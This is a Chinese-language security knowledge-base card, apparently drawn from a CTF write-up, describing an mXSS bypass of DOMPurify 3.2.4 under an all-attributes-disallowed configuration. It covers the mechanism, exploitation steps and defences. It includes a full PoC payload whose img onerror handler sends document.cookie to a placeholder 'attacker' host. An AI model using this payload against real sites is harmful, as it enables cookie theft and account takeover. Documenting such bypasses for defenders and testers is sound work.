---
id: web-generic-xss-dompurify-mathml-style-parser-confusion-mxss
title: DOMPurify 3.2.x 全禁属性配置下的 MathML/style 解析混淆 mXSS：净化后重组再解析复活 img onerror
type: scenario
domain: web
path: web/generic/xss
technique: dompurify-mathml-style-mxss-allowed-attr-empty
tags:
- web
- xss
- dompurify
- mxss
- sanitizer-bypass
- mathml
- svg
- mutation
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
affected_versions: 3.2.4（原文 package.json 依赖版本；引用的 3.2.3 非默认配置 bypass 在该版本实测同样生效）
verification:
  verified_by: verifier-V1032
  verified_at: '2026-12-10T07:55:02+08:00'
  notes: '已对照原文 safe layout revenge 段与图02/03/04核对：配置为 DOMPurify.sanitize 时 ALLOWED_ATTR: []、ALLOW_ARIA_ATTR: false、ALLOW_DATA_ATTR: false（原文代码）；图03 package.json 确认 dompurify 3.2.4；图04 检索到 DOMPurify 3.2.3 Bypass (Non-Default Config) 分析；payload <math><foo-test><mi><li><table><foo-test><li></li></foo-test><a><style><!{{content}}\${<{{content}}/style><{{content}}img src=x onerror=... 与原文逐字一致（仅外带域名替换为占位符），再用 content 置空穿插绕过 500 字符限制，与原文说明一致。机制（净化→序列化→浏览器二次解析，style 原始文本重排后 img/onerror 落入 HTML）为卡片对 mXSS 原理的补充解释，原文未逐步展开，卡内已注明。证据定级：原文有作者“即使版本不对，但事实证明绕过了”的实际测试声明，但无绕过截图或外带日志，confidence 由 low 上调为 medium 而非 high。与 verified 卡 web-generic-xss-dompurify-mathml-mglyph-namespace-confusion-mxss 的区分成立：该卡为 DOMPurify <2.0.17、form+mglyph/malignmark 命名空间混淆、默认配置；本卡为 3.2.4、非默认全禁属性配置、MathML/style 未知元素 payload；dedup 判 duplicate 0.954 系同大类相似，按不同版本/载荷独立成卡原则保留。affected_versions 3.2.4 与图03 package.json 一致且原文明确该依赖版本，保留正确。未验证点：未本地复跑 mXSS，未联网复核被引 3.2.3 分析原文。'
url: /docs/web/generic/xss/web-generic-xss-dompurify-mathml-style-parser-confusion-mxss/
draft: false
kb_aliases:
- DOMPurify 3.2.3 bypass
- DOMPurify 3.2.4 mXSS
- ALLOWED_ATTR 空数组绕过
- ALLOW_ARIA_ATTR false 绕过
- ALLOW_DATA_ATTR false 绕过
- math foo-test li table mXSS
- style 内 ${ 解析混淆
---

## 一句话结论

DOMPurify 3.2.x 即使在 `ALLOWED_ATTR: []`、`ALLOW_ARIA_ATTR: false`、`ALLOW_DATA_ATTR: false` 全禁属性的非默认配置下，仍可用「MathML 未知元素嵌套 + `<style>` 原始文本中的 `{{content}}`/`${` 解析混淆」构造 mXSS：净化阶段解析出的树里危险内容只是 style 文本，序列化后被浏览器重新解析时命名空间/集成点发生变化，`<img src=x onerror=...>` 落入 HTML 并执行。

## 原理

- DOMPurify 的工作方式是「DOM 解析 → 遍历净化 → 序列化字符串」，应用再把结果写回 `innerHTML`/模板渲染，浏览器会**第二次解析**这段字符串；HTML 规范不保证"解析-序列化-再解析"得到同一棵树，这是所有 mXSS 的前提。
- 布局 payload 使用 `<math><foo-test><mi><li><table>...` 这类未知元素与 MathML 文本集成点（mi/mtext 等）交错的畸形嵌套：第一次解析时，`<style>` 内的 `</style>`、`<img>` 等都被当作 CSS 原始文本，不构成元素；净化器看不到可执行节点，于是放行。
- 序列化会按树的实际结构重写标签（未知元素、表格 foster parenting、MathML/HTML 命名空间切换处的边界被重新排版），再次解析时 style 文本的边界被提前闭合，后面的 `<img src=x onerror=...>` 进入 HTML 命名空间并作为元素执行——属性白名单此时无关紧要，因为 img 与 onerror 是"净化之后才出现"的。
- 原文环境有 500 字符长度限制，因此把 payload 拆到 layout 与 content 两段，用 `{{content}}` 占位符穿插、并把 content 置空让占位符消失，最终拼成完整 payload（拼接本身不改变 mXSS 性质）。
- 版本边界：payload 出自公开的 DOMPurify 3.2.3「非默认配置」bypass 分析；原文应用为 `dompurify 3.2.4`，作者实测同样绕过。更高版本是否修复未验证。

## 触发条件

- 应用用 DOMPurify 净化后再把结果交给 innerHTML/模板渲染（任何"净化后重解析"的用法）；
- 配置为 `ALLOWED_ATTR: []`（并显式 `ALLOW_ARIA_ATTR: false`、`ALLOW_DATA_ATTR: false`）这类"看似最严"的非默认配置；
- DOMPurify 版本处于该 mXSS 影响范围（原文实测 3.2.4）；
- 攻击者可控制被净化的 HTML 字符串（可拆分布局与内容并以占位符拼接）。

## 利用步骤

1. 确认前端/服务端使用 DOMPurify 且净化结果会被 innerHTML/模板二次解析；确认版本（本例 package.json `dompurify: 3.2.4`）。
2. 按目标长度限制拆分 payload：layout 放主体（含 `{{content}}` 占位与 `${` 混淆），content 置空，使占位符在拼接后消失。
3. 提交布局与内容，服务端净化后生成 post 页面；访问该页面，浏览器二次解析触发 `<img onerror>`。
4. onerror 中执行 `window.open('http://attacker/?p='+document.cookie)` 外带（本例 bot 的 FLAG 在非 HttpOnly Cookie）。

## PoC

```text
# 布局（{{content}} 为占位符，content 置空后占位符消失；'$' 与 '{' 之间的反斜杠按目标环境调整）
<math><foo-test><mi><li><table><foo-test><li></li></foo-test><a>
<style>
<!{{content}}\${<{{content}}/style><{{content}}img src=x onerror="window.open('https://attacker/?p='+document.cookie)">
</style>
}
<foo-b id="><img src onerror='alert(1)'>">hmm...</foo-b></a></table></li></mi></foo-test></math>
```

```text
content: （空字符串）
```

## 变体与关联

- DOMPurify 历史 mXSS 变体：form+mglyph MathML 命名空间混淆（<2.0.17，见关联卡）、SVG 命名空间/注释混淆、sanitize-html 重解析等；本卡是 3.2.x 非默认配置下的 MathML/style 组合。
- 若应用在净化后还做字符串替换（占位符拼接），可叠加"两段分别净化、拼接逃逸"的属性注入（见同批占位符拼接卡）。
- 边界：原文未展开逐步解析细节，payload 结构与有效性依据引用分析及作者实测；未验证受影响版本区间与更高版本修复情况。

## 检测与防御

- 防御：升级 DOMPurify 至已修复版本；不要用 `ALLOWED_ATTR: []` 当作安全基线（mXSS 绕过属性白名单）；净化后避免二次字符串拼装，渲染时优先用文本节点/框架转义；部署 CSP 限制内联事件处理器。
- 检测：提交内容含 `math`/`style`/未知自定义元素畸形嵌套、`${` 与注释片段；对净化输出做二次解析一致性检查（如 DOMPurify 官方净化后再净化对比）。
